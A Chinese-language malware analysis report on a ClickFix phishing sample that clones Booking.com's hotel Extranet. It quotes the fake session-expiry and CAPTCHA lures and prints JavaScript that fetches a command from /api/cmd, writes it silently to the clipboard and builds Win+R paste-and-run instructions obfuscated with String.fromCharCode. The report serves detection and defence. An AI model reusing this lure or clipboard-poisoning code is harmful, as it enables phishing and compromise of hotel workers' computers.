# [sample] 2026-05 克隆 Booking.com 酒店 Extranet 后台叠加虚假人机验证与剪贴板投毒（ClickFix）样本

* **攻击类型**：假人机验证剪贴板投毒（ClickFix / Fake CAPTCHA）· 高拟真克隆 Booking.com 酒店管理后台（Extranet）订单页叠加全屏会话过期恐吓弹窗，诱导酒店员工执行剪贴板恶意命令
* **活跃时间与地区**：2026-05-27 首次捕获（MalwareBazaar 在野样本）· 针对 Windows 桌面端酒店商户运维人员投递（单样本 HTML 体积 154,616 字节），内嵌被克隆酒店实体标识为 `Mantra Bunbury`（`hotel_id=179929`、`res_id=5594560211`、`date_from=2026-05-25`）
* **涉事软件与样本**：
  * 伪装品牌与后台页面：完整保存并克隆 Booking.com 酒店 Extranet 后台订单管理页（`https://admin.booking.com/hotel/hoteladmin/extranet_ng/manage/booking.html`），弹窗品牌自称 `Booking.com Security`
  * 引用官方静态域与组件：`r-xx.bstatic.com`、OneTrust Cookie 脚本样式、`/cdn-cgi/scripts/5c5dd728/cloudflare-static/email-decode.min.js`
  * 同源交互遥测与命令下发接口：`/api/event`（脚本内拆分为 `'/api/ev'+'ent'` 上报 `desktop_visit`、`captcha_click`、`captcha_verified`、`command_copied`、`page_close`）与 `/api/cmd`（脚本内拆分为 `'/api/cm'+'d'` 拉取剪贴板载荷）
  * 样本 SHA-256：`a8602645ad4c7a9d4ee7e150e6a30102c32b38e5ae82349169e5da51db5b5927`
  * 本地样本总库路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/BookingExtranet-Phish_a8602645ad4c_a8602645ad4c7a9d4ee7e150e6a30102c32b38e5ae82349169e5da51db5b5927.zip` 与 `样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/BookingExtranet-Phish_a8602645ad4c7a9d.html`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：克隆酒店后台环境与 Windows 桌面端定向准入过滤

* **行为序列与强迫交互**：
  1. 攻击者将真实 Booking.com 酒店 Extranet 订单页面（含 `Mantra Bunbury` 酒店 ID `179929`、订单号 `5594560211` 及真实后台样式结构）完整保存为 154,616 字节 HTML 诱饵底板。
  2. 受害者打开页面后，内嵌脚本首先调用 `isMobile()` 与 `isWindows()` 进行终端环境筛选：移动端或非 Windows 设备会隐藏验证遮罩，分别展示 `#mobileBlock` 或 `#unsupportedOS` 拦截提示，同时向 `POST /api/event` 上报 `mobile_visit` 或 `unsupported_os`。
  3. 仅当确认为 Windows 桌面环境时，脚本上报 `desktop_visit`（含 UA、屏幕分辨率与语言），并在 400 毫秒后淡入全屏深色模糊遮罩 `#dimOverlay`（`z-index: 5000`）。
* **真实诱骗原话 / 界面文案**：

> **【非 Windows 终端过滤提示】**
> * `"This verification process is only compatible with Windows. Please reopen this link from a Windows computer."`（此验证流程仅兼容 Windows 系统。请从 Windows 电脑重新打开此链接。）

#### 阶段 2：全屏会话过期恐吓与 2 分钟倒计时紧迫施压

* **行为序列与强迫交互**：
  1. 遮罩层在被模糊化的 Booking.com 酒店后台画面正中央弹出深蓝顶栏模态框，以“会话已过期或需要重新验证，完成后方可查看预订详情与付款信息”为由制造业务紧迫感。
  2. 弹窗内置红色时钟图标与实时递减的 `2:00` 倒计时（`#countdown`），下方放置仿造的 reCAPTCHA 风格复选框 `"I'm not a robot"`（`#captchaRow`），诱使酒店前台或财务人员立即点击。
* **真实诱骗原话 / 界面文案**：

> **【Booking.com 会话验证弹窗文案】**
> * `"Session Verification Required"` / `"Booking.com Security"`（需要会话验证 / Booking.com 安全中心）
> * `"Your session has expired or requires re-verification. Complete the check below to access reservation details and payment information."`（您的会话已过期或需要重新验证。请完成下方的检查以访问预订详情和付款信息。）
> * `"Verification expires in 2:00"`（验证将在 2:00 后过期）
> * `"I'm not a robot"`（我不是机器人）

![阶段 2 实景（本机实拍）：脱机打开本样本渲染的 Booking.com 酒店后台模糊背景（左侧可见 Mantra Bunbury 与 179929 标识），中央弹出蓝色顶栏 Session Verification Required 模态框，显示会话过期提示、红色 2:00 倒计时与 I'm not a robot 复选框](../../assets/samples/web/a8602645ad4c_offline_browser.png)

#### 阶段 3：点击假验证码触发剪贴板静默投毒

* **行为序列与强迫交互**：
  1. 受害者点击 `"I'm not a robot"` 复选框后，页面显示蓝色旋转加载动画并向 `POST /api/event` 上报 `captcha_click`。
  2. 同一时刻，脚本向 `POST /api/cmd`（源码中拆分为 `'/api/cm'+'d'`）发送会话令牌 `{token: T}` 拉取恶意命令字符串 `_p`。
  3. 经过 1,800 毫秒加载后，复选框变为蓝色对勾且文案切换为 `"Verified"`，脚本上报 `captcha_verified` 并静默调用 `navigator.clipboard.writeText(_p)` 将恶意命令写入系统剪贴板。
* **真实诱骗原话 / 界面文案**：

> **【人机验证通过态提示】**
> * `"Verified"`（已验证）

#### 阶段 4：展开 `Win + R` 三步引导诱导本机执行剪贴板命令

* **行为序列与强迫交互**：
  1. 写入剪贴板后延迟 600 毫秒，弹窗下方展开 `#captchaSteps` 区域，调用 `buildSteps()`（内部将关键英语词句拆分为 `String.fromCharCode` ASCII 码序列拼接以规避静态关键字扫描）渲染三步式“浏览器安全验证”快捷键操作指引，并上报 `command_copied`。
  2. 界面同步禁用鼠标右键菜单（`contextmenu`），并在标签页关闭（`beforeunload`）时上报 `page_close` 与停留秒数 `time_on_page`。
  3. 一旦酒店员工按提示按下 `Win + R`、`Ctrl + V` 与 `Enter`，即在本地执行剪贴板中的恶意载荷，进而导致酒店终端沦陷或 Booking.com Extranet 后台会话被盗取。
* **真实诱骗原话 / 界面文案**：

> **【Browser Security Verification 三步快捷键执行引导（由 `String.fromCharCode` 动态还原）】**
> * `"Browser Security Verification"`（浏览器安全验证）
> * `"1. Open Run dialog"` — `Win` + `R`（1. 打开“运行”对话框 — 按下 Win + R）
> * `"2. Paste the verification command"` — `Ctrl` + `V`（2. 粘贴验证命令 — 按下 Ctrl + V）
> * `"3. Confirm"` — `Enter`（3. 确认 — 按下 Enter 键）
> * `"Waiting for verification..."`（正在等待验证……）

---

### 真实样本静态逆向与代码对抗特征

* **关键字符串拆分、`String.fromCharCode` 混淆与剪贴板投毒脚本**（摘自本地样本 `BookingExtranet-Phish_a8602645ad4c7a9d.html`）：
  * 页面通过 `saved from url` 完整保留官方后台 DOM 作为视觉底板，并利用接口名拼接与 ASCII 字符码动态拼装 `Win + R` 引导文案逃避静态文本检测：

```javascript
function q(s){
  fetch('/api/ev'+'ent',{method:'POST',headers:{'Content-Type':'application/json'},
  body:JSON.stringify({token:T,event:s[0],data:s[1]||{}}),keepalive:true}).catch(function(){});
}

function buildSteps(el){
  var a=[
    [String.fromCharCode(79,112,101,110)+' '+String.fromCharCode(82,117,110)+' '+String.fromCharCode(100,105,97,108,111,103),
     '<kbd>'+String.fromCharCode(87,105,110)+'</kbd> + <kbd>'+String.fromCharCode(82)+'</kbd>'],
    [String.fromCharCode(80,97,115,116,101)+' the '+String.fromCharCode(118,101,114,105,102,105,99,97,116,105,111,110)+' '+String.fromCharCode(99,111,109,109,97,110,100),
     '<kbd>'+String.fromCharCode(67,116,114,108)+'</kbd> + <kbd>'+String.fromCharCode(86)+'</kbd>'],
    [String.fromCharCode(67,111,110,102,105,114,109),
     '<kbd>'+String.fromCharCode(69,110,116,101,114)+'</kbd>']
  ];
  ...
}

fetch('/api/cm'+'d',{method:'POST',headers:{'Content-Type':'application/json'},
  body:JSON.stringify({token:T})}).then(function(r){return r.json();}).then(function(j){
  if(j.ok&&j.d)_p=j.d;
}).catch(function(){});
...
if(_p){
  var n=navigator,w=n.clipboard||{};
  (w.writeText||function(){return Promise.resolve()}).call(w,_p).catch(function(){});
}
```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：无（本档案基于本地捕获在野恶意样本静态逆向与脱机渲染取证撰写）。
* **真实下载样本**：
  * MalwareBazaar 在野样本池捕获实样 | SHA-256：`a8602645ad4c7a9d4ee7e150e6a30102c32b38e5ae82349169e5da51db5b5927`
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/BookingExtranet-Phish_a8602645ad4c_a8602645ad4c7a9d4ee7e150e6a30102c32b38e5ae82349169e5da51db5b5927.zip`
  * 本地样本总库载荷：[BookingExtranet-Phish_a8602645ad4c7a9d.html](file:///C:/my_huawei/端安全检测智能体/样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/BookingExtranet-Phish_a8602645ad4c7a9d.html)
